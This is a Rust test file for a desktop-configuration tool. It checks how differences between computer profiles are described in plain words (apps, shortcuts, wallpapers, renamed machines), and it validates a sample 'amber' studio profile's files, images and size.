        let shortcut = "[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"\n[appearance]\nwallpaper = { file = \"assets/harbor.jpg\" }\n";
        let old = setups("", &[("desktop", ""), ("thinkpad", "")]);
        let new = setups(
            shortcut,
            &[
                ("desktop", &format!("{shortcut}{BLENDER}")),
                ("thinkpad", shortcut),
            ],
        );
        assert_eq!(
            list(&old, &new),
            [
                said("Blender installed on desktop", &["desktop"]),
                said("Super + B opens Blender", &[]),
                said("Wallpaper: harbor.jpg", &[]),
            ]
        );
    }

    #[test]
    fn a_value_names_its_computer_before_the_colon() {
        let small = "[appearance]\nwallpaper = { file = \"assets/harbor-small.jpg\" }";
        let old = setups("", &[("desktop", ""), ("thinkpad", "")]);
        let new = setups("", &[("desktop", ""), ("thinkpad", small)]);
        assert_eq!(
            list(&old, &new),
            [said(
                "Wallpaper on thinkpad: harbor-small.jpg",
                &["thinkpad"]
            )]
        );
    }

    #[test]
    fn values_stay_readable_with_a_name_in_front() {
        let old = setups("", &[("desktop", ""), ("thinkpad", "")]);
        for (rest, text) in [
            ("[services]\nprinting = true", "Printing on thinkpad: on"),
            ("[night-light]\non = true", "Night light on thinkpad: on"),
            (
                "[[shortcut]]\nkeys = \"Super+T\"\nrun = \"foot\"",
                "Super + T on thinkpad runs foot",
            ),
            (
                "[files]\n\"~/x\" = { include = true, encrypted = true }",
                "~/x is in the repo on thinkpad, encrypted",
            ),
            ("[keep]\nfolders = [\"~/x\"]", "~/x is kept on thinkpad"),
        ] {
            let new = setups("", &[("desktop", ""), ("thinkpad", rest)]);
            assert_eq!(list(&old, &new), [said(text, &["thinkpad"])]);
        }
    }

    #[test]
    fn several_names_read_like_a_sentence() {
        let old = setups("", &[("a", ""), ("b", ""), ("c", ""), ("d", "")]);
        let new = setups(
            "",
            &[("a", BLENDER), ("b", BLENDER), ("c", BLENDER), ("d", "")],
        );
        assert_eq!(
            list(&old, &new),
            [said("Blender installed on a, b and c", &["a", "b", "c"])]
        );
    }

    #[test]
    fn a_single_computer_is_never_named() {
        let old = setups("", &[("desktop", "")]);
        let new = setups(BLENDER, &[("desktop", BLENDER)]);
        assert_eq!(list(&old, &new), [said("Blender installed", &[])]);
        // Nor when the profile had no folder for it before.
        assert_eq!(
            list(&setups("", &[]), &new),
            [said("Blender installed", &[])]
        );
        assert_eq!(
            list(&setups("", &[]), &setups(BLENDER, &[])),
            [said("Blender installed", &[])]
        );
    }

    #[test]
    fn moving_an_app_to_one_computer_removes_it_from_the_other() {
        // `Remove` for the thinkpad moves the entry from doma.toml to the file of the desktop.
        let old = setups(BLENDER, &[("desktop", BLENDER), ("thinkpad", BLENDER)]);
        let new = setups("", &[("desktop", BLENDER), ("thinkpad", "")]);
        assert_eq!(
            list(&old, &new),
            [said("Blender removed on thinkpad", &["thinkpad"])]
        );
    }

    #[test]
    fn a_new_computer_is_compared_with_what_all_have_in_common() {
        let old = setups(BLENDER, &[("desktop", BLENDER)]);
        let krita = "[software]\napps = [\"blender\", \"krita\"]";
        let new = setups(BLENDER, &[("desktop", BLENDER), ("thinkpad", krita)]);
        assert_eq!(
            list(&old, &new),
            [
                said("Krita installed on thinkpad", &["thinkpad"]),
                said("thinkpad is new in your setup", &[]),
            ]
        );
        assert_eq!(
            list(&new, &old),
            [said("thinkpad isn't in your setup any more", &[])]
        );
    }

    #[test]
    fn a_new_name_is_one_difference() {
        let old = setups("", &[("desktop", ""), ("thinkpad", BLENDER)]);
        let new = setups("", &[("desktop", ""), ("travel", BLENDER)]);
        assert_eq!(
            list(&old, &new),
            [said("thinkpad is now called travel", &[])]
        );
    }

    #[test]
    fn a_new_name_and_something_new_for_all_are_two_differences() {
        let krita = "[software]\napps = [\"krita\"]";
        let both = "[software]\napps = [\"krita\", \"blender\"]";
        let old = setups("", &[("desktop", ""), ("thinkpad", BLENDER)]);
        let new = setups(krita, &[("desktop", krita), ("travel", both)]);
        assert_eq!(
            list(&old, &new),
            [
                said("Krita installed", &[]),
                said("thinkpad is now called travel", &[]),
            ]
        );
    }

    #[test]
    fn two_packages_of_one_app_have_one_name_on_all_computers() {
        let apps = |names: &str| format!("[software]\napps = [{names}]");
        let godot = apps("\"godot\"");
        let old = setups("", &[("desktop", &godot), ("thinkpad", "")]);
        let new = apps("\"godot_4\"");
        let new = setups(&new, &[("desktop", &new), ("thinkpad", &new)]);
        assert_eq!(
            list(&old, &new),
            [
                said("Godot (godot_4) installed", &[]),
                said("Godot (godot) removed on desktop", &["desktop"]),
            ]
        );
    }

    #[test]
    fn a_new_name_takes_the_computers_own_picture_along() {
        let own = |name: &str| {
            format!(
                "{BLENDER}\n[appearance]\nwallpaper = {{ file = \"hosts/{name}/assets/a.jpg\" }}"
            )
        };
        let old = setups("", &[("desktop", ""), ("thinkpad", &own("thinkpad"))]);
        let new = setups("", &[("desktop", BLENDER), ("travel", &own("travel"))]);
        assert_eq!(
            list(&old, &new),
            [
                said("Blender installed on desktop", &["desktop"]),
                said("thinkpad is now called travel", &[]),
            ]
        );
    }

    #[test]
    fn the_only_computer_can_get_a_new_name_too() {
        let old = setups("", &[("desktop", BLENDER)]);
        let renamed = || said("desktop is now called studio", &[]);
        assert_eq!(list(&old, &setups("", &[("studio", BLENDER)])), [renamed()]);
        // There is no doubt which one it was, even if something else changed with it.
        let krita = "[software]\napps = [\"blender\", \"krita\"]";
        assert_eq!(
            list(&old, &setups("", &[("studio", krita)])),
            [said("Krita installed", &[]), renamed()]
        );
    }

    #[test]
    fn another_name_and_another_setup_make_another_computer() {
        let old = setups("", &[("desktop", ""), ("thinkpad", "")]);
        let new = setups("", &[("desktop", ""), ("travel", BLENDER)]);
        assert_eq!(
            list(&old, &new),
            [
                said("Blender installed on travel", &["travel"]),
                said("travel is new in your setup", &[]),
                said("thinkpad isn't in your setup any more", &[]),
            ]
        );
    }

    #[test]
    fn a_command_on_one_computer_still_comes_first() {
        let old = setups("", &[("desktop", ""), ("thinkpad", "")]);
        let new = setups(
            BLENDER,
            &[
                ("desktop", BLENDER),
                ("thinkpad", &format!("{BLENDER}\n[[startup]]\nrun = \"x\"")),
            ],
        );
        assert_eq!(
            list(&old, &new),
            [
                said("Runs at sign-in on thinkpad: x", &["thinkpad"]),
                said("Blender installed", &[])
            ]
        );
    }
}

/// `profiles/amber`: the finished animation studio of docs/PROFILES.md, for tests, VMs and people who want to look.
mod amber {
    use super::*;
    use std::path::{Path, PathBuf};

    fn root() -> PathBuf {
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../../profiles/amber")
    }

    fn profile() -> Profile {
        Profile::load(&root(), None).unwrap_or_else(|problems| panic!("{problems}"))
    }

    fn setup_of(computer: Option<&str>) -> Setup {
        let setup = profile().setup(computer);
        setup.unwrap_or_else(|problems| panic!("{problems}"))
    }

    fn has(setup: &Setup, app: &str) -> bool {
        setup.software.apps.iter().any(|name| name == app)
    }

    #[test]
    fn it_has_two_computers_and_several_files() {
        assert_eq!(profile().computers(), ["desktop", "thinkpad"]);
        for computer in ["desktop", "thinkpad"] {
            let hardware = profile().hardware(computer);
            let hardware = hardware.unwrap_or_else(|problems| panic!("{problems}"));
            assert!(
                !hardware.displays.is_empty() && !hardware.disks.is_empty(),
                "{computer}"
            );
        }
        let text = std::fs::read_to_string(root().join("doma.toml")).unwrap();
        assert!(text.contains("imports = ["));
    }

    #[test]
    fn super_b_opens_blender_which_is_only_on_the_desktop() {
        for computer in [None, Some("desktop"), Some("thinkpad")] {
            let setup = setup_of(computer);
            let mut shortcuts = setup.shortcuts.iter();
            let blender = shortcuts.find(|s| s.keys == "Super+B").unwrap();
            assert_eq!(blender.open.as_deref(), Some("blender"));
            assert_eq!(has(&setup, "blender"), computer == Some("desktop"));
            assert!(has(&setup, "firefox") && has(&setup, "krita"));
            assert_eq!(setup.services.get("printing"), Some(&true));
        }
    }

    #[test]
    fn each_has_a_wallpaper_that_fits_its_screen() {
        for (computer, name, size) in [
            (None, "assets/harbor.jpg", (3840, 2160)),
            (Some("desktop"), "assets/harbor.jpg", (3840, 2160)),
            (
                Some("thinkpad"),
                "hosts/thinkpad/assets/harbor-small.jpg",
                (1920, 1080),
            ),
        ] {
            let wallpaper = setup_of(computer).appearance.wallpaper.unwrap();
            assert_eq!(wallpaper.file, name);
            assert_eq!(profile().assets(computer), [name]);
            assert_eq!(jpeg_size(&root().join(name)), size);
        }
        // Not used by any setting: what a test can change the wallpaper to.
        assert_eq!(jpeg_size(&root().join("assets/default.jpg")), (2560, 1600));
    }

    /// Width and height from the first frame header.
    fn jpeg_size(path: &Path) -> (u16, u16) {
        let bytes = std::fs::read(path).unwrap();
        assert!(
            bytes.starts_with(&[0xff, 0xd8]) && bytes.ends_with(&[0xff, 0xd9]),
            "a whole JPEG"
        );
        let number = |at: usize| u16::from_be_bytes([bytes[at], bytes[at + 1]]);
        let mut at = 2;
        while !matches!(bytes[at + 1], 0xc0..=0xc2) {
            at += 2 + usize::from(number(at + 2));
        }
        (number(at + 7), number(at + 5))
    }

    #[test]
    fn it_keeps_what_a_new_profile_keeps() {
        let rules = setup_of(None).keep.folders;
        for folder in default_folders() {
            assert_eq!(
                folder_state(&rules, &folder),
                FolderState::Persistent,
                "{folder}"
            );
        }
        assert_eq!(folder_state(&rules, "~/Scratch"), FolderState::Temporary);
    }

    #[test]
    fn the_files_in_home_are_the_included_ones() {
        let rules = setup_of(None).files;
        let home = root().join("home");
        let (mut folders, mut files) = (vec![home.clone()], Vec::new());
        while let Some(folder) = folders.pop() {
            for entry in std::fs::read_dir(folder).unwrap() {
                let path = entry.unwrap().path();
                if path.is_dir() {
                    folders.push(path);
                } else {
                    files.push(path);
                }
            }
        }
        assert!(files.len() > 2);
        for file in files {
            let path = format!("~/{}", file.strip_prefix(&home).unwrap().display());
            let (_, rule) = file_rule(&rules, &path).unwrap_or_else(|| panic!("{path}"));
            assert!(rule.include && !rule.encrypted, "{path}");
            assert_eq!(
                looks_secret(&path, &std::fs::read(&file).unwrap()),
                None,
                "{path}"
            );
        }
        let (_, contract) = file_rule(&rules, "~/Projects/harbor/contract.pdf").unwrap();
        assert!(!contract.include);
    }

    #[test]
    fn it_is_small_enough_for_any_git_host() {
        let (mut folders, mut total) = (vec![root()], 0);
        while let Some(folder) = folders.pop() {
            for entry in std::fs::read_dir(folder).unwrap() {
                let entry = entry.unwrap();
                let about = entry.metadata().unwrap();
                if about.is_dir() {
                    folders.push(entry.path());
                }
                total += about.len();
            }
        }
        assert!(total < 5_000_000, "{total} bytes");
    }

    #[test]
    fn from_a_new_profile_to_the_studio_in_plain_words() {
        let mut fresh = with("[appearance]\nwallpaper = { file = \"assets/default.jpg\" }");
        fresh.keep.folders = default_folders();
        assert_eq!(
            texts(&fresh, &setup_of(Some("desktop"))),
            [
                "Super + R runs mpv --loop ~/Scratch/render/latest.mp4",
                "Account name: amber",
                "Audacity installed",
                "Blender installed",
                "Firefox installed",
                "Inkscape installed",
                "Kdenlive installed",
                "Krita installed",
                "mpv installed",
                "Printing on",
                "Ctrl + Alt + S opens Control Panel",
                "Super + B opens Blender",
                "Super + E opens Explorer",
                "Super + K opens Krita",
                "Super + W opens Firefox",
                "Wallpaper: harbor.jpg",
                "Night light on",
                "Night light: 3600 K",
                "Night light from 21:00",
                "Night light until 06:30",
                "Time zone: Europe/Lisbon",
                "~/.cache/cycles is kept",
                "~/Projects/harbor is in the repo",
                "~/Projects/harbor/contract.pdf is left out of the repo",
                "Your name: Amber",
                "Earlier versions stay for 14 days",
            ]
        );
    }

    #[test]
    fn what_a_commit_changed_on_which_computer() {
        let new = Setups::of(&profile()).unwrap_or_else(|problems| panic!("{problems}"));
        assert_eq!(differences_everywhere(&new, &new, &app_title), []);

        // The commit before: the picture it replaced, and no Blender yet.
        let mut old = new.clone();
        let desktop = old.computers.get_mut("desktop").unwrap();
        desktop.software.apps.retain(|app| app != "blender");
        for setup in old.computers.values_mut().chain([&mut old.common]) {
            setup
                .shortcuts
                .retain(|shortcut| shortcut.keys != "Super+B");
        }
        for setup in [old.computers.get_mut("desktop").unwrap(), &mut old.common] {
            setup.appearance.wallpaper.as_mut().unwrap().file = "assets/default.jpg".into();
        }
        let list = differences_everywhere(&old, &new, &app_title);
        assert_eq!(
            list.into_iter().map(|d| d.text).collect::<Vec<_>>(),
            [
                "Blender installed on desktop",
                "Super + B opens Blender",
                "Wallpaper on desktop: harbor.jpg",
            ]
        );
    }
}
